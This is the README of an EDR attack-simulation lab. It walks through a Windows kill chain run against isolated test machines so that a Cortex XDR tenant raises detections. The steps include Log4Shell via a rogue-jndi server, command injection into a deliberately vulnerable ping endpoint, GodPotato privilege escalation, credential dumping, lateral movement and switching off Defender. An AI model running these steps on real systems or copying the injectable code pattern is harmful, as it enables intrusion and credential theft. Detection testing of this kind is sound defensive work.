# Windows EDR attack simulation (Cortex XDR, detect-not-prevent)

A live Windows kill-chain that lights up a **Cortex XDR** tenant with a broad
spread of detections for showcase purposes. Attacks are **detected, not
prevented** (Windows Defender realtime protection is disabled on the targets so
Cortex is the sole EDR and nothing is quarantined out from under the demo).

> **Sandbox / demo only.** Run this exclusively against the isolated lab you
> own (AWS account `059865586885`, `ap-southeast-1`). Everything is confined to
> the lab VPC; nothing is exposed to the internet.

This is a **different scenario** from the Linux/K8s Spring4Shell bank attacker
in [`../`](../) (`attack.sh`). This one targets standalone Windows EC2 boxes with
the Cortex agent installed from the **`singlife-lab-windows`** installation
package.

---

## Architecture

```
  Kali attacker (172.31.19.214)                 box1 victim  EC2AMAZ-NTQK2VQ (172.31.21.189)
  ─────────────────────────────                 ───────────────────────────────────────────
  :80    http.server  (payload pull)  <───────  pulls chain.ps1 / privesc.ps1 / GodPotato
  :1389  rogue-jndi LDAP              <───────  Log4j JNDI callback (CVE-2021-44228)
  :8000  rogue-jndi class server      <───────  malicious-class fetch
  /root/www: chain.ps1, privesc.ps1,   ───────> :8080 LabDiagWeb  (python.exe, OS cmd injection)
             GodPotato-NET4.exe,        ───────> :9090 LabStmtApi  (java.exe, Log4j 2.14.1)
             PrintSpoofer64.exe
                                                       │  P8 lateral (WMI / admin share)
                                                       ▼
                                       box2 target  EC2AMAZ-N8NUHA2 (172.31.22.176)
```

Causality roots at the **exploited process** (`python.exe` / `java.exe`), not the
SSM agent, because every payload is delivered through a real remote exploit.

The three legs (see [`detonate.sh`](detonate.sh)):

| Leg | Vector | Payload | Fires |
|-----|--------|---------|-------|
| **C** | Log4Shell CVE-2021-44228 → box1:9090, JNDI → Kali rogue-jndi | rogue-jndi `--command` | Suspicious Input Deserialization (Exploit Protection) |
| **A** | OS command injection → box1:8080 `/ping?host=` | [`payloads/chain.ps1`](payloads/chain.ps1) P0–P8 | discovery, WildFire malware, fileless PS/AMSI, LSASS+SAM dump, fodhelper UAC, persistence, vssadmin, ransomware canary, **lateral → box2** |
| **B** | OS command injection → box1:8080 `/ping?host=` | [`payloads/privesc.ps1`](payloads/privesc.ps1) | SeImpersonate → **SYSTEM** (GodPotato T1134), SAM/SYSTEM/LSASS dump as SYSTEM |

Typical yield: **~45 alerts** in **2 cases** — box1 (the bulk) + box2 lateral
(a separate case; Cortex does not auto-stitch cross-host, link manually if you
want one storyline).

---

## Fast path — boxes are still alive (the usual case)

The lab infra tends to survive for weeks. If the four EC2 boxes are still up
and the Cortex agents enrolled, re-running is ~3 commands:

```bash
aws sso login --profile AWSAdministratorAccess-059865586885

cd attacker/windows-edr
./preflight.sh          # verify agents/Defender-off/vuln-apps/SG; starts the Log4j app
./detonate.sh           # fire legs C, A, B (prints DETONATION_START_UTC)
```

Then verify on the tenant (Cortex lags a few minutes):

```bash
START=<DETONATION_START_UTC minus 1 min> END=<+20 min> \
  /Users/bechong/Documents/github/sirius/backend/.venv/bin/python verify_cortex.py
```

`preflight.sh` and `detonate.sh` read [`env.txt`](env.txt) for instance IDs /
IPs — **update that file if any box was rebuilt with new IDs/IPs.**

---

## Prerequisites

- Valid SSO: `aws sso login --profile AWSAdministratorAccess-059865586885`.
- Boxes driven via **SSM RunCommand only** (corp net blocks outbound 22). See
  [`ssmrun.sh`](ssmrun.sh).
- On each target box:
  - Cortex XDR agent installed (`singlife-lab-windows` package), `cyserver` +
    `xdrhealth` services running, tenant policy in **detect** (not prevent) mode.
  - **Windows Defender realtime protection OFF** — without this, box2 produces
    zero cloud alerts (Defender quarantines the transferred PE and blocks the
    AMSI payload before Cortex sees them):
    `Set-MpPreference -DisableRealtimeMonitoring $true` (Tamper Protection must be
    off for it to stick; verify with `Get-MpComputerStatus`).
- box1 vuln apps running: `LabDiagWeb` (:8080) + `LabStmtApi` (:9090). The Log4j
  task is often `Ready` not `Running` after a reboot — `preflight.sh` starts it
  (`schtasks /run /tn LabStmtApi`).
- Kali staging present in `/root/www`: `chain.ps1`, `privesc.ps1`,
  `GodPotato-NET4.exe`, `PrintSpoofer64.exe`; payload server on :80; rogue-jndi
  on :1389/:8000.
- Security-group rules: Kali→box1 `8080,9090`; box1→Kali `80,1389,8000`
  (see "SG drift" below).

---

## Staging (injecting the labadmin password)

`payloads/chain.ps1` ships with a `__LABPW__` placeholder for the box2 local-admin
password used by the P8 lateral leg — **the real password is never committed.**
Before serving it from Kali, inject the value from Terraform:

```bash
PW=$(terraform -chdir=/Users/bechong/Documents/github/sirius/terraform/lab-endpoints \
       output -raw lab_admin_password)
sed "s/__LABPW__/$PW/" payloads/chain.ps1 > /tmp/chain.ps1
# copy /tmp/chain.ps1 and payloads/privesc.ps1 to Kali /root/www via SSM/scp
```

`privesc.ps1` has no secrets. Both scripts hardcode the current lab IPs/hostnames
(box2, Kali) — update them if those boxes are rebuilt.

---

## Verify

`detonate.sh` prints `DETONATION_START_UTC`. Feed a tight window to
[`verify_cortex.py`](verify_cortex.py). Keep it tight (~20 min) — `get_alerts`
does **not** allow server-side filtering on host/name (HTTP 500), so a wide
window lets cloud-posture alerts saturate the 100-row cap. On-box proof:

- box1: `C:\Windows\Temp\{log4shell_proof.txt, gp_out.txt, sam_sys.save}`
- box2: `C:\Windows\Temp\{pwned2.txt, amsi_from_box1.txt}`

> The ransomware-canary files look stale on a re-run (`Rename-Item` can't
> overwrite pre-existing `.locked` files) — that's cosmetic; the behavioral
> alerts still fire. Confirm the run via the Kali `httpd.log` `GET /chain.ps1`
> timestamp + the fresh box2 artifacts above.

---

## Troubleshooting

**Log4Shell leg gets HTTP 000 on :9090** — `LabStmtApi` isn't listening. Run it:
`schtasks /run /tn LabStmtApi` (preflight does this). It also needs a Windows
**Firewall** inbound allow for 9090 (the SG allows it, but the host FW may not).

**SG payload-pull rules drift off** — the Kali SG has an inline SSH ingress that
conflicts with the separate `aws_vpc_security_group_ingress_rule` resources, so
**any** `terraform apply` touching the Kali SG revokes ports 80/1389/8000. Do
**NOT** `terraform apply` to fix it — repair surgically:

```bash
for P in 80 1389 8000; do
  aws ec2 authorize-security-group-ingress --group-id "$KALI_SG" \
    --ip-permissions "IpProtocol=tcp,FromPort=$P,ToPort=$P,UserIdGroupPairs=[{GroupId=$LAB_SG}]"
done   # SG IDs in env.txt
```

**box2 produces no alerts** — Defender realtime is back on; disable it (above).

**Legs A/B curl returns 000** — expected; the backgrounded PowerShell inherits
the app socket. Verify by artifacts, not the curl exit.

---

## Full rebuild (boxes destroyed)

If the lab was torn down (`terraform -chdir=.../terraform/lab-endpoints destroy`),
re-provision with the Sirius `terraform/lab-endpoints` project, then rebuild the
victim apps + Kali staging. The victim-app source and external tools are **not**
committed here (the Java/Python vuln apps live on box1 `C:\labapp`; the offensive
binaries are third-party). To capture the exact current victim-app source into
this folder, with a valid SSO session run:

```bash
./ssmrun.sh "$BOX1_ID" AWS-RunPowerShellScript <(echo 'Get-Content C:\labapp\app.py,C:\labapp\VulnApp.java,C:\labapp\run_stmt.cmd -Raw')
```

Rebuild recipe (summary — see the Sirius memory notes for full detail):

- **box1 `LabDiagWeb`** — Python 3.12 stdlib `http.server` "SingLife Network
  Diagnostics" at `C:\labapp\app.py`, OS command injection on `/ping?host=`
  (`subprocess.run("ping -n 1 "+host, shell=True)`). Runs as a SYSTEM/`svc_web`
  scheduled task `LabDiagWeb` (AtStartup) so `python.exe` is the persistent
  Causality Group Owner. Foothold user `svc_web` = **standard** user holding only
  `SeImpersonatePrivilege` + `SeBatchLogonRight` (via `secedit`), mirroring a
  service identity — that's what `privesc.ps1` escalates from.
- **box1 `LabStmtApi`** — "SingLife Statements API", stdlib `com.sun.net.httpserver`
  on :9090, logs `User-Agent`/query via **Log4j 2.14.1**. Run via
  `java.exe -Dcom.sun.jndi.ldap.object.trustURLCodebase=true
  -Dcom.sun.jndi.rmi.object.trustURLCodebase=true` (trustURLCodebase REQUIRED on
  modern JDK) from scheduled task `LabStmtApi` → `C:\labapp\run_stmt.cmd`.
- **Kali external tools** — GodPotato (`GodPotato-NET4.exe`) + PrintSpoofer64 from
  their upstream GitHub releases; **rogue-jndi** (veracode-research) built to
  `RogueJndi-1.1.jar`, launched as:
  ```
  java -jar target/RogueJndi-1.1.jar \
    --command "powershell -EncodedCommand <PS64>" --hostname 172.31.19.214
  ```
  Use the `o=reference` endpoint (`RemoteReference`→`Runtime.exec`, works
  standalone), **not** `o=tomcat` (needs Tomcat's `javax.el`). Payload server:
  `cd /root/www && python3 -m http.server 80`.
- Disable Windows Defender realtime on **both** boxes before detonating.

---

## Files

| File | Purpose |
|------|---------|
| [`env.txt`](env.txt) | Current instance IDs / IPs / SG IDs (update on rebuild) |
| [`ssmrun.sh`](ssmrun.sh) | Run a command file on a box via SSM RunCommand |
| [`preflight.sh`](preflight.sh) | Health-check all components; start the Log4j app |
| [`detonate.sh`](detonate.sh) | Fire legs C, A, B from Kali |
| [`payloads/chain.ps1`](payloads/chain.ps1) | P0–P8 kill chain (labadmin pw = `__LABPW__` placeholder) |
| [`payloads/privesc.ps1`](payloads/privesc.ps1) | SeImpersonate → SYSTEM via GodPotato |
| [`verify_cortex.py`](verify_cortex.py) | Query the tenant for the resulting alerts/cases |
